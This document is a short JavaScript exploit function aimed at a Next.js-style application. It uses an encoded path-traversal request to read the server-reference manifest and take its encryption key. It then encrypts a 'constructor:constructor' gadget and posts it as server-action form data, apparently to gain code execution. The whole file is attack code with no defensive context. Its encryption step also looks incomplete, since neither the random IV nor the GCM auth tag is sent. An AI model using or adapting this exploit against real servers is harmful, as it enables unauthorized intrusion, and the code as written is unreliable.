const crypto = require("crypto");

async function exploit(target, buildId) {
  const path = `/_next/data/${buildId}/app/..%5C..%5C..%5Cserver-reference-manifest.json`;
  const resp = await fetch(target + path);
  const manifest = await resp.json();
  const key = Buffer.from(manifest.encryptionKey, "base64");
  const cipher = crypto.createCipheriv("aes-256-gcm", key, crypto.randomBytes(12));
  const gadget = '1:{}\n0:["$1:constructor:constructor"]\n';
  const enc = Buffer.concat([cipher.update(gadget), cipher.final()]).toString("base64");
  const form = new FormData();
  form.append("$ACTION_REF_1", "");
  form.append("$ACTION_1:0", JSON.stringify({ id: "deadbeef", bound: "$@1" }));
  form.append("$ACTION_1:2", JSON.stringify(enc));
  await fetch(target + "/", { method: "POST", body: form });
}
